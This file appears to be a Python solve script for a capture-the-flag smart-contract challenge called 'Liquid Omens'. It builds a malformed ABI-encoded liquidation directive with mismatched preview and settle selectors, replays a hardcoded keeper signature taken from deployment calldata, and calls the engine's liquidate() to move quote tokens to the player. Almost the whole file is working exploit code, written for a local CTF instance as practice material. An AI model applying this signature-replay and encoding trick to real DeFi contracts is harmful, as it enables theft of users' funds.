#!/usr/bin/env python3
"""
Liquid Omens - solve script

Usage:
    python3 solve.py
"""

from eth_abi import encode
from eth_account import Account
from eth_utils import keccak
import os
import sys
from web3 import Web3


RPC_URL = "http://localhost:8545"
CHALLENGE_ADDRESS = "0xccE6d2829898eA934bdFa2bb8DbF9319a73277dF"
DEFAULT_MNEMONIC = "test test test test test test test test test test test junk"
PRIVATE_KEY_ENV_VAR = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR = "CTF_RPC_URL"

PREVIEW_DOMAIN = keccak(text="LIQUID_OMENS_PREVIEW_V1")
LIQUIDATION_DIRECTIVE_KIND = 1
PREVIEW_SELECTOR = bytes.fromhex("daa98890")
SETTLE_SELECTOR = bytes.fromhex("83b3094a")


CHALLENGE_ABI = [
    {
        "name": "PLAYER",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "quoteToken",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "engine",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

ENGINE_ABI = [
    {
        "name": "keeperSigner",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "liquidate",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [
            {"name": "directive", "type": "bytes"},
            {"name": "signature", "type": "bytes"},
        ],
        "outputs": [{"type": "uint256"}],
    },
]

ERC20_ABI = [
    {
        "name": "balanceOf",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"name": "account", "type": "address"}],
        "outputs": [{"type": "uint256"}],
    }
]


def build_tx_base(w3: Web3, sender):
    nonce = w3.eth.get_transaction_count(sender.address)
    base = {
        "from": sender.address,
        "nonce": nonce,
        "chainId": w3.eth.chain_id,
        "gas": 500_000,
    }

    latest = w3.eth.get_block("latest")
    if "baseFeePerGas" in latest:
        priority = w3.to_wei(2, "gwei")
        base["maxPriorityFeePerGas"] = priority
        base["maxFeePerGas"] = latest["baseFeePerGas"] * 2 + priority
    else:
        base["gasPrice"] = w3.eth.gas_price

    try:
        base["gas"] = w3.eth.estimate_gas(base)
    except Exception:
        pass

    return base


def send_contract_tx(w3: Web3, fn, sender):
    base = build_tx_base(w3, sender)
    base["gas"] = fn.estimate_gas({"from": sender.address}) + 50_000
    tx = fn.build_transaction(base)
    signed = sender.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"transaction reverted: {tx_hash.hex()}")
    return receipt


def build_malformed_directive() -> bytes:
    words = [
        LIQUIDATION_DIRECTIVE_KIND.to_bytes(32, "big"),
        (0x80).to_bytes(32, "big"),
        (4).to_bytes(32, "big"),
        PREVIEW_SELECTOR.ljust(32, b"\x00"),
        (4).to_bytes(32, "big"),
        SETTLE_SELECTOR.ljust(32, b"\x00"),
    ]
    return b"".join(words)


def get_prestored_keeper_signature():
    # The challenge setup stores a pre-signed keeper signature via recordDirective().
    # It was extracted from the deployment calldata (block 24785949, last tx).
    # The keeper signed the digest for highlyProfitableTradingStrategy() selector.
    r = bytes.fromhex("08cc167075a9e4c20c8a3881b732ebf246bef699afb9388fcf2e7c0a40e74fc3")
    s = bytes.fromhex("77909e53e91a5b9ce45fd83cd43bbba267e7d4840fd9cb0f892f5f9d998ecb33")
    v = bytes([0x1b])  # 27
    return r + s + v


def main():
    if len(sys.argv) not in (1, 3, 4):
        print(
            f"{__doc__}\nEnvironment:\n"
            f"    {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
            f"    {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
        )
        sys.exit(1)

    if len(sys.argv) == 1:
        rpc_url = os.environ.get(RPC_URL_ENV_VAR, RPC_URL)
        challenge_addr = Web3.to_checksum_address(CHALLENGE_ADDRESS)
        player_private_key = os.environ.get(PRIVATE_KEY_ENV_VAR)
    elif len(sys.argv) == 3:
        rpc_url = sys.argv[1]
        challenge_addr = Web3.to_checksum_address(sys.argv[2])
        player_private_key = os.environ.get(PRIVATE_KEY_ENV_VAR)
    else:
        rpc_url = sys.argv[1]
        challenge_addr = Web3.to_checksum_address(sys.argv[2])
        player_private_key = sys.argv[3]

    if not player_private_key:
        raise SystemExit(f"missing private key: set {PRIVATE_KEY_ENV_VAR} or pass it as the third argument")

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    if not w3.is_connected():
        raise SystemExit("cannot connect to RPC")

    player = Account.from_key(player_private_key)

    challenge = w3.eth.contract(address=challenge_addr, abi=CHALLENGE_ABI)
    engine_addr = challenge.functions.engine().call()
    quote_addr = challenge.functions.quoteToken().call()
    expected_player = challenge.functions.PLAYER().call()

    engine = w3.eth.contract(address=engine_addr, abi=ENGINE_ABI)
    quote = w3.eth.contract(address=quote_addr, abi=ERC20_ABI)
    onchain_keeper = engine.functions.keeperSigner().call()

    print(f"[*] Chain ID         : {w3.eth.chain_id}")
    print(f"[*] Challenge        : {challenge_addr}")
    print(f"[*] Player address   : {player.address}")
    print(f"[*] Challenge PLAYER : {expected_player}")
    print(f"[*] Engine           : {engine_addr}")
    print(f"[*] Onchain keeper   : {onchain_keeper}")
    print(f"[*] Quote token      : {quote_addr}")

    if Web3.to_checksum_address(expected_player) != player.address:
        raise SystemExit("provided player key does not match challenge.PLAYER()")

    before_balance = quote.functions.balanceOf(player.address).call()
    print(f"[*] Quote before     : {w3.from_wei(before_balance, 'ether')} oUSD")

    directive = build_malformed_directive()
    signature = get_prestored_keeper_signature()
    print(f"[*] Using pre-stored keeper signature from recordDirective setup call")

    print(f"[*] Directive len    : {len(directive)} bytes")
    print(f"[*] Submitting exploit liquidation")

    receipt = send_contract_tx(
        w3,
        engine.functions.liquidate(directive, signature),
        player,
    )

    after_balance = quote.functions.balanceOf(player.address).call()
    solved = challenge.functions.isSolved().call()

    print(f"[*] Tx hash          : {receipt.transactionHash.hex()}")
    print(f"[*] Quote after      : {w3.from_wei(after_balance, 'ether')} oUSD")
    print(f"[*] Solved           : {solved}")

    if not solved:
        raise SystemExit("exploit tx succeeded, but challenge is not solved")


if __name__ == "__main__":
    main()
